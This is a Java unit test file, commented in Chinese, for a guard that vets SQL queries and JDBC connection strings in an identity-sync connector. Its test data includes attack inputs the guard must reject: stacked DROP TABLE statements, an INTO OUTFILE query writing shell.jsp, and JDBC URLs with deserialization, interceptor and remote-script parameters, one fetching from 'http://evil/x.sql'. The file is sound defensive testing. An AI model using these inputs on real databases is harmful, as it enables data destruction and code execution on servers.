package com.nexusiam.sync.connector;

import org.junit.jupiter.api.DisplayName;
import org.junit.jupiter.api.Test;
import org.junit.jupiter.api.Timeout;

import java.util.Arrays;
import java.util.List;
import java.util.concurrent.TimeUnit;

import static org.junit.jupiter.api.Assertions.assertEquals;
import static org.junit.jupiter.api.Assertions.assertNotNull;
import static org.junit.jupiter.api.Assertions.assertNull;
import static org.junit.jupiter.api.Assertions.assertTrue;

/**
 * DATABASE 身份源的语句与连接串守卫（纯函数，无 Spring / 无 DB）。
 *
 * <p>这些语句会发到<b>客户方的权威库</b>上执行，全文由租户管理员在配置里手写，所以它是安全边界。
 * 保存期与运行期都调本类，因此这里验的是那两条路径共同的判据。</p>
 *
 * <p>用例的取舍标准是「漏掉这一条会真的出事」，而不是让分支覆盖率好看：
 * 前缀、分号、{@code INTO OUTFILE}、加锁子句、数据修改型 CTE 各自对应一种能落到客户库上的动作；
 * 字面量与注释的剥离则对应反面后果——一次误报就把管理员推向「怎么改都通不过」。</p>
 */
class JdbcSourceGuardTest {

    // ================================================================== 放行的形态

    @Test
    @DisplayName("SELECT / WITH / 括号开头的只读语句放行，首尾空白与结尾单个分号不算多语句")
    void plainReadsAreAllowed() {
        for (String sql : List.of(
                "SELECT id FROM hr_user",
                "  select a, b from t where a = 1  ",
                "WITH x AS (SELECT id FROM t) SELECT * FROM x",
                "(SELECT id FROM a) UNION (SELECT id FROM b)")) {
            assertNull(JdbcSourceGuard.queryViolation(sql), "不该被拒: " + sql);
        }
    }

    @Test
    @DisplayName("写关键字出现在字符串字面量里不算写操作：备注文本是同步库的常态")
    void keywordsInsideLiteralsAreNotCode() {
        for (String sql : List.of(
                "SELECT id FROM t WHERE remark = '请执行 delete 掉旧版本'",
                "SELECT id FROM t WHERE reason = 'update failed; rollback'",
                "SELECT `update` FROM t",
                "SELECT \"for update\" AS label FROM t")) {
            assertNull(JdbcSourceGuard.queryViolation(sql), "不该被拒: " + sql);
        }
    }

    @Test
    @DisplayName("敏感内容留在注释里不算代码：-- 与块注释都吃到结束位置")
    void keywordsInsideCommentsAreNotCode() {
        for (String sql : List.of(
                "SELECT id FROM t -- 原来这里想 delete from t; drop table t",
                "SELECT id FROM t /* into outfile '/tmp/x' */",
                "SELECT id FROM t /* 未闭合的块注释")) {
            assertNull(JdbcSourceGuard.queryViolation(sql), "不该被拒: " + sql);
        }
    }

    // ================================================================== 拒绝的形态

    @Test
    @DisplayName("非只读开头一律拒：写入与 DDL 都没有理由出现在身份源配置里")
    void nonReadPrefixIsRejected() {
        for (String sql : List.of(
                "DELETE FROM t",
                "UPDATE t SET a = 1",
                "INSERT INTO t VALUES (1)",
                "DROP TABLE t",
                "TRUNCATE TABLE t",
                "; SELECT 1")) {
            String reason = JdbcSourceGuard.queryViolation(sql);
            assertNotNull(reason, sql);
            assertTrue(reason.contains("SELECT"), sql + " -> " + reason);
        }
    }

    @Test
    @DisplayName("拒绝分号：开了 allowMultiQueries 的驱动上，后续语句确实会被执行")
    void stackedStatementsAreRejected() {
        String reason = JdbcSourceGuard.queryViolation("SELECT id FROM t; DROP TABLE t");

        assertNotNull(reason);
        assertTrue(reason.contains("分号"), reason);
    }

    @Test
    @DisplayName("拒绝INTO OUTFILE / DUMPFILE ：SELECT 开头、没有分号，但它是在数据库服务器上写文件")
    void fileWriteClauseIsRejected() {
        for (String sql : List.of(
                "SELECT * FROM t INTO OUTFILE '/var/lib/mysql-files/shell.jsp'",
                "SELECT 1 INTO DUMPFILE '/tmp/x'")) {
            String reason = JdbcSourceGuard.queryViolation(sql);
            assertNotNull(reason, sql);
            assertTrue(reason.contains("OUTFILE"), sql + " -> " + reason);
        }
    }

    @Test
    @DisplayName("拒绝加锁子句：周期性的批量扫描给业务表加行锁，将阻塞生产库写入")
    void lockClausesAreRejected() {
        for (String sql : List.of(
                "SELECT * FROM t WHERE id = 1 FOR UPDATE",
                "SELECT * FROM t FOR SHARE",
                "SELECT * FROM t FOR NO KEY UPDATE",
                "SELECT * FROM t LOCK IN SHARE MODE",
                "select 1 from dual for   update")) {
            String reason = JdbcSourceGuard.queryViolation(sql);
            assertNotNull(reason, sql);
            assertTrue(reason.contains("加锁子句"), sql + " -> " + reason);
        }
    }

    @Test
    @DisplayName("拒绝数据修改型 CTE ：WITH 开头也是「合法查询」，但确实会写入数据")
    void dataModifyingCteIsRejected() {
        String reason = JdbcSourceGuard.queryViolation(
                "WITH x AS (DELETE FROM t RETURNING *) SELECT * FROM x");

        assertNotNull(reason);
        assertTrue(reason.contains("WITH"), reason);
    }

    @Test
    @DisplayName("只对 WITH 开头的语句补扫写关键字：非 CTE 分支里再扫只会误伤列名")
    void writeKeywordsAreOnlyScannedForCteStatements() {
        assertNull(JdbcSourceGuard.queryViolation(
                "SELECT id, update_count AS deletes FROM t"));
    }

    @Test
    @DisplayName("语句缺失交给必填校验：本类只判形态，不加第二重职责")
    void blankSqlIsLeftToRequiredChecks() {
        assertNull(JdbcSourceGuard.queryViolation(null));
        assertNull(JdbcSourceGuard.queryViolation("   "));
    }

    // ================================================================== 剥离函数本身

    @Test
    @DisplayName("删掉的内容用等长空格补回：前后 token 不会粘连成一个假 token")
    void strippedPartsBecomeSpaces() {
        // 粘连成 select1 会让只读前缀判定当场失效，这是这条规则唯一的用处
        assertEquals(List.of("SELECT", "1"),
                Arrays.asList(JdbcSourceGuard.stripNonCode("SELECT/*x*/1").split("\\s+")));
        assertEquals(List.of("SELECT", "1"),
                Arrays.asList(JdbcSourceGuard.stripNonCode("SELECT-- c\n1").split("\\s+")));
    }

    @Test
    @DisplayName("未闭合的引号与注释吃到串尾，且不会退化成死循环")
    @Timeout(value = 5, unit = TimeUnit.SECONDS)
    void unterminatedConstructsTerminate() {
        for (String sql : List.of(
                "SELECT 1 /*",
                "SELECT 1 --",
                "SELECT 'unterminated",
                "SELECT `unterminated",
                "SELECT \"unterminated",
                "SELECT 1 -- x\n/* y",
                "'' `` \"\" /**/ --")) {
            // 剥干净 = 结果里不留任何引号与注释符；剩下的是空白也说明「整段都不是代码」
            String stripped = JdbcSourceGuard.stripNonCode(sql);
            assertTrue(stripped.chars().noneMatch(c -> c == '\'' || c == '`' || c == '"'
                    || c == '/' || c == '-'), sql + " -> [" + stripped + "]");
        }
    }

    @Test
    @DisplayName("反斜杠转义与双写引号都不算结束引号：判错就会把后面的分号暴露成多语句")
    void quoteEscapesAreHonoured() {
        assertEquals("SELECT 1 FROM t WHERE a =",
                JdbcSourceGuard.stripNonCode("SELECT 1 FROM t WHERE a = 'it\\'s ; fine'"));
        assertEquals("SELECT 1 FROM t WHERE a =",
                JdbcSourceGuard.stripNonCode("SELECT 1 FROM t WHERE a = 'it''s ; fine'"));
        // 反引号是标识符引用，MySQL 在这里不做反斜杠转义
        assertEquals("SELECT FROM t",
                JdbcSourceGuard.stripNonCode("SELECT `a\\'b` FROM t").replaceAll("\\s+", " ").trim());
    }

    // ================================================================== JDBC 连接串

    @Test
    @DisplayName("常规连接参数放行：主机、端口、库名、字符集、超时都不在黑名单里")
    void ordinaryUrlsAreAllowed() {
        for (String url : List.of(
                "jdbc:mysql://10.0.0.5:3306/hr?useSSL=false&characterEncoding=UTF-8",
                "jdbc:mysql://db.internal:3306/hr?serverTimezone=Asia/Shanghai&connectTimeout=3000",
                "jdbc:postgresql://10.0.0.5:5432/hr",
                "jdbc:sqlserver://host;databaseName=hr;encrypt=true",
                // 主机名恰好叫 logger：判据是「参数名 + =」，不是子串
                "jdbc:mysql://logger/logger")) {
            assertNull(JdbcSourceGuard.urlViolation(url), "不该被拒: " + url);
        }
    }

    @Test
    @DisplayName("拒绝驱动行为参数：每一个都是「连接后由驱动执行额外操作」的入口")
    void driverBehaviourParamsAreRejected() {
        for (String url : List.of(
                "jdbc:mysql://h/db?autoDeserialize=true",
                "jdbc:mysql://h/db?queryInterceptors=com.evil.X",
                "jdbc:mysql://h/db;allowLoadLocalInfile=true",
                "jdbc:mysql://h/db?useSSL=false&socketFactory=com.evil.X",
                "jdbc:postgresql://h/db?sslsocketfactory=com.evil.X",
                "jdbc:h2:tcp://h/mem:db;INIT=RUNSCRIPT FROM 'http://evil/x.sql'",
                "jdbc:mysql://h/db?logger=file")) {
            String reason = JdbcSourceGuard.urlViolation(url);
            assertNotNull(reason, url);
            assertTrue(reason.contains("驱动参数"), url + " -> " + reason);
        }
    }

    @Test
    @DisplayName("参数名出现就拒，不看取值：把取值解析留在规则里，攻击面会跟着驱动细节变")
    void paramIsRejectedRegardlessOfItsValue() {
        assertNotNull(JdbcSourceGuard.urlViolation("jdbc:mysql://h/db?autoDeserialize=false"));
        assertNotNull(JdbcSourceGuard.urlViolation("jdbc:mysql://h/db?ALLOWLOADLOCALINFILE=true"));
    }

    @Test
    @DisplayName("报错不回显连接串：它常带口令，而这句话会进同步明细与控制台")
    void urlIsNeverEchoedBack() {
        String reason = JdbcSourceGuard.urlViolation(
                "jdbc:mysql://u:TopSecret%40pw@h/db?autoDeserialize=true");

        assertNotNull(reason);
        assertTrue(reason.indexOf("TopSecret") < 0, reason);
        assertTrue(reason.contains("autodeserialize"), "要指出是哪个参数，否则管理员无从删起: " + reason);
    }

    @Test
    @DisplayName("连接串缺失交给必填校验")
    void blankUrlIsLeftToRequiredChecks() {
        assertNull(JdbcSourceGuard.urlViolation(null));
        assertNull(JdbcSourceGuard.urlViolation("  "));
    }
}
